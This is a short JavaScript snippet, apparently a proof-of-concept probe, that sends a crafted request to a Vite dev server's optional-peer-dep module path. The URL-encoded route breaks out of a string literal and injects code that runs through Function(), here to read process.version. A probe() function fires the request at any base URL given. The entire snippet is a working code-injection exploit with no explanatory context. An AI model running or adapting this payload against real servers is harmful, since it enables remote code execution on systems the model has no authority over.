const route = "/@id/__vite-optional-peer-dep:%60);%0Anew%20Worker(new%20URL(%22./a.js%22,import.meta.url),%7Bget%20type()%7Breturn%20Function(%22return%20process.version%22)()%7D%7D)//";
async function probe(base) { return fetch(base + route); }
